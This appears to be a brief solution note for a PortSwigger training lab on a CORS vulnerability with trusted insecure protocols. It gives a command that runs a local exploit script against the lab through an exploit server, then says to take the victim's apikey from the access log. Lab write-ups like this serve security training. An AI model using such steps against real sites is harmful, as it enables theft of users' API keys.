# CORS vulnerability with trusted insecure protocols

https://portswigger.net/web-security/cors/lab-breaking-https-attack

## Exploit

1. `python -m lib.cors.subdomain <lab-url> <exploit-url> --path /accountDetails`
2. Click "Access log" on the exploit server, copy the victim's `apikey`, and submit it as the solution.
